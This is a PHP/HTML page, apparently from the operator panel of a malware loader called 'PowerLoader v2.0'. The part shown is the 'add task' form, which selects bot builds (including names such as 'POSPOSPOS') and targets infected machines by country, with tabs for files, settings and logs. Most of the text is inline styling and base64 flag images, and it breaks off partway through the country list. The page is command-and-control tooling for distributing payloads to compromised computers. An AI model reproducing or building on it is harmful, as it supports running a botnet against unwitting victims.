<?php
require_once('../MielPops_inc/config.php');
require_once('../MielPops_inc/functions.php');
insert_log();
?>
<!DOCTYPE html>
<html lang=en-US>
  <!--
MielPops!
--><meta charset=utf-8>
<title>PowerLoader v2.0</title>
<style>html,body{margin:0px;padding:0px;direction:ltr;font:0.9em tahoma,arial,verdana,sans-serif,Lucida Sans;background:#cce3ee;width:100%;height:100%}#top_menu{overflow:hidden;position:absolute;left:0px;top:0px;height:45px;width:100%;background:url(data:image/gif;base64,R0lGODlhAgAtAMQAACZFcylKfihIeSlLfypNgylNgidHdydFdCdFcyhKfShJfCpOhipPhitQiCpNhSlLgC1RiyhJeyhIeidHeCdGdSpOhSpPhydGdipPiCZEciZEcSlMgStQiSZDcAAAAAAAACH/C1hNUCBEYXRhWE1QPD94cGFja2V0IGJlZ2luPSLvu78iIGlkPSJXNU0wTXBDZWhpSHpyZVN6TlRjemtjOWQiPz4gPHg6eG1wbWV0YSB4bWxuczp4PSJhZG9iZTpuczptZXRhLyIgeDp4bXB0az0iQWRvYmUgWE1QIENvcmUgNS4wLWMwNjAgNjEuMTM0Nzc3LCAyMDEwLzAyLzEyLTE3OjMyOjAwICAgICAgICAiPiA8cmRmOlJERiB4bWxuczpyZGY9Imh0dHA6Ly93d3cudzMub3JnLzE5OTkvMDIvMjItcmRmLXN5bnRheC1ucyMiPiA8cmRmOkRlc2NyaXB0aW9uIHJkZjphYm91dD0iIiB4bWxuczp4bXBNTT0iaHR0cDovL25zLmFkb2JlLmNvbS94YXAvMS4wL21tLyIgeG1sbnM6c3RSZWY9Imh0dHA6Ly9ucy5hZG9iZS5jb20veGFwLzEuMC9zVHlwZS9SZXNvdXJjZVJlZiMiIHhtbG5zOnhtcD0iaHR0cDovL25zLmFkb2JlLmNvbS94YXAvMS4wLyIgeG1wTU06T3JpZ2luYWxEb2N1bWVudElEPSJ4bXAuZGlkOjM3RTU5RDg1RjhCM0UwMTE4N0VFQjUwRjFBNEEwRTVDIiB4bXBNTTpEb2N1bWVudElEPSJ4bXAuZGlkOjg1QTMzNkE2QkM2MDExRTA5RjcyODQ0RjRCNDJBQ0I4IiB4bXBNTTpJbnN0YW5jZUlEPSJ4bXAuaWlkOjg1QTMzNkE1QkM2MDExRTA5RjcyODQ0RjRCNDJBQ0I4IiB4bXA6Q3JlYXRvclRvb2w9IkFkb2JlIFBob3Rvc2hvcCBDUzUgV2luZG93cyI+IDx4bXBNTTpEZXJpdmVkRnJvbSBzdFJlZjppbnN0YW5jZUlEPSJ4bXAuaWlkOkYyM0Q5OTBBOTFCNEUwMTE4Qzc4RkRCNDhEMjkzMjlCIiBzdFJlZjpkb2N1bWVudElEPSJ4bXAuZGlkOjM3RTU5RDg1RjhCM0UwMTE4N0VFQjUwRjFBNEEwRTVDIi8+IDwvcmRmOkRlc2NyaXB0aW9uPiA8L3JkZjpSREY+IDwveDp4bXBtZXRhPiA8P3hwYWNrZXQgZW5kPSJyIj8+Af/+/fz7+vn49/b19PPy8fDv7u3s6+rp6Ofm5eTj4uHg397d3Nva2djX1tXU09LR0M/OzczLysnIx8bFxMPCwcC/vr28u7q5uLe2tbSzsrGwr66trKuqqainpqWko6KhoJ+enZybmpmYl5aVlJOSkZCPjo2Mi4qJiIeGhYSDgoGAf359fHt6eXh3dnV0c3JxcG9ubWxramloZ2ZlZGNiYWBfXl1cW1pZWFdWVVRTUlFQT05NTEtKSUhHRkVEQ0JBQD8+PTw7Ojk4NzY1NDMyMTAvLi0sKyopKCcmJSQjIiEgHx4dHBsaGRgXFhUUExIREA8ODQwLCgkIBwYFBAMCAQAAIfkEAAAAAAAsAAAAAAIALQAABTsgBHFkSTYcpmKWxVhLJTsOQRTFpm/PMwyBQCKhUEQiEolAMJkYDJcoZXo4IBAAQGab0Xg1nbB4TO6EAAA7)repeat-x;-webkit-box-shadow:0px 0px 3px #222;-moz-box-shadow:0px 0px 3px #222;box-shadow:0px 0px 3px #222}#main_container{position:relative;top:65px;left:50%;margin-left:-512px;padding:0px;background:#ffffff;-webkit-box-shadow:0px 0px 3px #222;-moz-box-shadow:0px 0px 3px #222;box-shadow:0px 0px 3px #222;width:1024px;border-radius:7px 7px 7px 7px}#top_menu a{color:#fff;margin-right:10px;text-shadow:0 2px 0 black;cursor:pointer;text-decoration:none}#top_menu a:hover{text-shadow:0 1px 6px #ffffff}a{cursor:pointer;text-decoration:underline;color:#133c4f}a:hover{text-decoration:none}a.razdel{padding:5px;background:#f6f6f6;border-radius:3px;color:#c8c8c8}a.razdel:hover{background:#f1f1f1;color:#133c4f}form{margin:0px;padding:0px}input[type="submit"]{padding:3px;border-radius:3px;cursor:pointer;background:#294c81;color:#fff;font:11px verdana,tahoma,arial,sans-serif,Lucida Sans;text-shadow:0 1px 1px #000000;border:1px solid #3c65a5}input[type="submit"]:hover{background:#293d63}input[type="text"],select{border:1px solid #c8c8c8;background:#fffccc}input[type="text"]:hover{background:#fefde9}input[type="text"]:focus{-webkit-box-shadow:0px 0px 3px #eee330;-moz-box-shadow:0px 0px 3px #eee330;box-shadow:0px 0px 3px #eee330}td{vertical-align:top}td.td_col_zag{text-align:right;border-bottom:1px dashed #c8c8c8;font-weight:bold;vertical-align:middle!important}td.td_col_list{border-bottom:1px dashed #c8c8c8;vertical-align:middle!important}</style>
<meta name=referrer content=no-referrer><link rel="shortcut icon" type=image/x-icon href=data:image/x-icon;base64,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><meta http-equiv=content-security-policy content="default-src 'none'; font-src 'self' data:; img-src 'self' data:; style-src 'unsafe-inline'; media-src 'self' data:; script-src 'unsafe-inline' data:; object-src 'self' data:; frame-src 'self' data:;"></head>
<body>
<div id=top_menu>
 <div style=position:relative;left:50%;top:12px;text-align:left;margin-left:-512px;width:1024px>
 <span><a href=index.php>Stats</a></span>
 <span><a href=tasks.php>Tasks</a></span>
 <span><a href=files.php>Files</a></span>
 <span><a href=settings.php>Settings</a></span>
 <span><a href=logs.php>Logs</a></span>
 </div>
</div>
<div id=main_container>
 <div style=padding:20px> <div style=margin-bottom:20px>
 <a class=razdel href="tasks.php">All list</a>
 <a class=razdel href=addtask.php>Add</a>
 </div><form action="addtask.php" method="post" enctype="multipart/form-data">
 <table cellpadding=3 cellspacing=3 width=100%>
 <tbody><tr>
 <td class=td_col_zag width=30%>Name</td>
 <td class=td_col_list width=70%><input name=tName type=text value></td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Builds</td>
 <td class=td_col_list width=70%><input type=checkbox name=tBuild[120] checked value=on>120&nbsp;&nbsp;<input type=checkbox name=tBuild[buildx] checked value=on>buildx&nbsp;&nbsp;<input type=checkbox name=tBuild[test111] checked value=on>test111&nbsp;&nbsp;<input type=checkbox name=tBuild[test] checked value=on>test&nbsp;&nbsp;<input type=checkbox name=tBuild[b18] checked value=on>b18&nbsp;&nbsp;<input type=checkbox name=tBuild[jnew] checked value=on>jnew&nbsp;&nbsp;<input type=checkbox name=tBuild[dema] checked value=on>dema&nbsp;&nbsp;<input type=checkbox name=tBuild[upX] checked value=on>upX&nbsp;&nbsp;<input type=checkbox name=tBuild[caxcax] checked value=on>caxcax&nbsp;&nbsp;<input type=checkbox name=tBuild[1111111111] checked value=on>1111111111&nbsp;&nbsp;<input type=checkbox name=tBuild[POSPOSPOS] checked value=on>POSPOSPOS&nbsp;&nbsp; </td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Status</td>
 <td class=td_col_list width=70%>
 <select name=tState><option value=running selected>Working<option value=stopped>Stopped</select>
 </td>
 </tr>
 <tr>
 <td class=td_col_zag width=30%>Countries (<a id=aSelectAll href=#>All</a>)</td>
 <td class=td_col_list width=70%><table class=c111><tbody><tr><td><nobr>
 <input id=fiIT type=checkbox name=taskCountries[IT] value=1>
 <label for=fiIT>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAPdMTACFAOLi4t7e3uYAAPITE/lVVfT09PU9PewAAPIuLli6WQBXAPENDf7+/ly9XPMAAEOvQlS2VQB9AHvKewBlAFS5VPUlJfMZGU+2TwB2APMyMuAAAACJAMLCwvcxMUm0SfQfH/YrK3nIeXTGdOXl5QBvAACRAPQ2Nli8WM3NzfYsLMjIyEuzS/g3NzqqOmjCaPpcXPM1NfZERGC/Ydvb2/X19d0AAP39/fv7+/z8/Pb29vr6+vn5+fj4+Pf39yH5BAAAAAAALAAAAAAQAAsAAAaLwFOnEwiUBILBoAZpJhIBCmU0cuBwOl0uZjAAEh0K7bG4ank912cFIARGZAk2h/Z9RJeZm5SyZM49Pj94IQh7fi10gT87FyEYhhMkGSARdYw2jwUoBBMwlRGLOzYHGAUFGxwaMBERL4KjBwcFDQ0KHCZjCxKCmAcyGwoKNxoVFQwMKiwsHs0cHDfRQQA7>&nbsp;IT</label>
 </nobr><td><nobr>
 <input id=fiAU type=checkbox name=taskCountries[AU] value=1>
 <label for=fiAU>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAKy201NqpsmJlgAtjsd3g1pyrJePsuGNkOfp8I8rSEFcnQAAMgAAUiNBisnQ4gAAEuNpaLS91HaLu0pjopupywACZY+dwmh9sjVRl/GmpE1rqjpWmYt2nW2Bs5WkxrrD2kVfnnGFuDBNlElinz5Zm9Zmaudxb+jM0d3DzHU9aaGiwqWy0H+Jt+Xd5p+5292ss7OCmKSQrId/p7dxh+i5vmtFdd7h6+BvcOR+f+rGye3Y3EtNjcTL39ykqs0JCd64viH5BAAAAAAALAAAAAAQAAsAAAaXQIJskEgMUrOKkjFiLBa7XOvVQ+kAktCF51gVFr4DDgIx3UoFzeQCwAQWCVoGh8scYAHKhIQBdBYsJyoCAi4/MRQfHxgWERELNQYXHBwaIQYgXiITFiMLFRIFaQETCgobGCIeIiAPoAUrDhMgp6kNtwoPDCEFNggUJKgiDSAeDSS6Wh48ogGkChE2Fhu6DE5PTw/aDw3bQQA7>&nbsp;AU</label>
 </nobr><td><nobr>
 <input id=fiES type=checkbox name=taskCountries[ES] value=1>
 <label for=fiES>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAAPxcXPpTU/X1Jfb2K/QtLfxjY+bmAP5yc/7+dvMWFv39APz8TOwAAPMAAP39bfLyE/7+Wvv7RfdLS/pERPQzM/k8PfDyQfT1O/1ra/96evdEROxoVfU7O+UAAPg2NvENDfb2MPPzGfkAAPT0H/j4NuAAAPn5PPXDsf39U/F+V+7fTu3gjfUhIezT1Pnx1vXq4ra7nezhQvj0S9/fAPLzVfTuV+xTUfxMTPK9sMDOqOCMUeSnSuvJS90AAP0AAP8AACH5BAAAAAAALAAAAAAQAAsAAAaFwJ/w5yv6RMiGksH4ZZ6ZwwGDKRQAgYCkmQF4s7fJpOKhELYKBARSU8kiERMJNBDIDGkILbVZWeR0AiMXeAgoJxstODFzdSMhhAoOCy46Ni8qgY8PkZM5PDswFo4hDw8gMyIFY2QEBCwsCQkfHwQlql9aGhocHBRmBD1KDUzFHcclJT3LQQA7>&nbsp;ES</label>
 </nobr><td><nobr>
 <input id=fiDE type=checkbox name=taskCountries[DE] value=1>
 <label for=fiDE>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAPDcbqU/L/x1dfnrl6h9L7W1q6iGL/NHR5mLffWmVvayaZSUh6SkmWloaUpIOnhMS+0pKfblh518fHh4ePpmZvyyqfE8PJ13L/tsbPjlZfXhV0pKR+rTLO+SNu7YOoxlZfLcSPPgevKbRLOKL1hYWOuJJ/lgYLakL2k5OT8/OvZSUu8zM7q6sfdZWb1BMZuEL/zVpMq4r/KAcINbW+bNHeoeHmZJPOiCHe/gba2to5VycoCBgfvxopyckOjPIj8/LyH5BAAAAAAALAAAAAAQAAsAAAaHwI1j6Ej9jsikg8UsFHJQBqPXWyx+y91uMml4SaTNJoX42WISiU73+cwecBSq7KoIBBiKqaU6HCwrEDIBdXh6fH6AEIKEFXl7fX+BEDWDBDAKCgmbIiIdHSUlNwoBJzwZGRoaICAeHhwcPjQ4LycDtwMRuiG8AL4AFyPCIwQEBscvBBfKFxdBADs=">&nbsp;DE</label>
 </nobr><td><nobr>
 <input id=fiGB type=checkbox name=taskCountries[GB] value=1>
 <label for=fiGB>
 <img src="data:image/gif;base64,R0lGODlhEAALAMQAAP5RTlBlsQAUbZC20/mRjc3V6vg0NZhLaf39+xgrjrrP7b+ZtaGt1vyur+pgVfmFfGGDwYqZz/5jYnubxP/r6jxSrIUbN3GEx9vh9Kxhf+G+32RztcLE3dnd7f7+/////yH5BAAAAAAALAAAAAAQAAsAAAWBYKRMUNllWRcEFXRMTONhDOMRhBdF3IMMEEWj8Yl8JJLPpUH4MBIQRkTz+BwBR0qhckl0PNYwABv+eAoZAnLMNrjdAMu3/HGHEfhtJFCgJO11CwkBAhUMHw8EG3UGCBUIBA4RAgMeDxwXFx5jCCscCA4bEwcBCaYFFhYFAqwJAwkhADs=">&nbsp;GB</label>
 </nobr><td><nobr>
 <input id=fiNZ type=checkbox name=taskCountries[NZ] value=1>
 <label for=fiNZ>
 <img src=data:image/gif;base64,R0lGODlhEAALANUAABcwirBWaY5ZfYZSeuSFhS1CleV4dwAAMgAATwAADrFHVlVnq2thmWJkoaZ3lUpdpWN0s0dUmpecxeTCyiI5kPGqqJV4nXI6ZzVKmUFVoDpPnDxRnkVZo8KDlGp6tgAAX09hqIUXPUBUoS0Xa38jSUZGjshmcM8ZGd5tbm9/uebP1+DU35eHr39hkJFfhOK4vueUldiqtIh8qbNhd38VO10jXcNxgWUfU19vr9ihqti6xdmyunlCbtWJkVNTmsNgaiH5BAAAAAAALAAAAAAQAAsAAAaOQFvrQwshbrMPYrk8HEaTVSynU0k8EJwDtwAdTjCCAWUYPzIuk6vwOJBeFQKh0nNwNphBYcBJMCYsHR0SOxYbMxF7AS4JNTI+LS0lDRYYPwEUFDwaCR8pIA8cGRoYBQWZAAAYnR6hIqSmqBeqnRAcr6WnFAAKChcFCQhZC12hGRsaEQKmwQhOzwcJ0tPSQQA7>&nbsp;NZ</label>
 </nobr><td><nobr>
 <input id=fiUS type=checkbox name=taskCountries[US] value=1>
 <label for=fiUS>
 <img src="data:image/gif;base64,R0lGODlhEAALANUAAGNjtvr6+vb29fHx8fxGRvkQEP15eatjSuNjSjx6+TV0+f2Kd+np6dvb2PxUVPx4YttjSvsrK5q7/PxlZrpjSvw6Oubm5e7u7sljSgR09Z1jSvT080iB+gBMtkF9+vofHwBpu/f39uLi3/syMtVjSqG+/C9y+Ozs7KLA/GNlwPyBbO3t6gNx5QArs/2XhpGRgKysn+z+/rS0qPR0XuXl/P7KwcnJwf39Wzh3+f7+/fv/+vHx7wNv4df+/f3h3GNnxCH5BAAAAAAALAAAAAAQAAsAAAaMwJ/wl0oBjqoHYgmB/HIoXSkgoQYCoawA9kNxOJ5EAmcyTByEiouUmnoEiYspMxhcTreNrR1OKOYgaBUjEQsYAAEJAwonLCIddwwMFj0yABI4fzwgHS2DER8fCwciAQIbG3aRkxYNPi8qNWZoaRGgBbgqGg0BMVqoqTsrNBYiM0sITU0kGBQUBwca0kEAOw==">&nbsp;US</label>
 </nobr><tr><td><nobr>
 <input id=fiFR type=checkbox name=taskCountries[FR] value=1>
 <label for=fiFR>
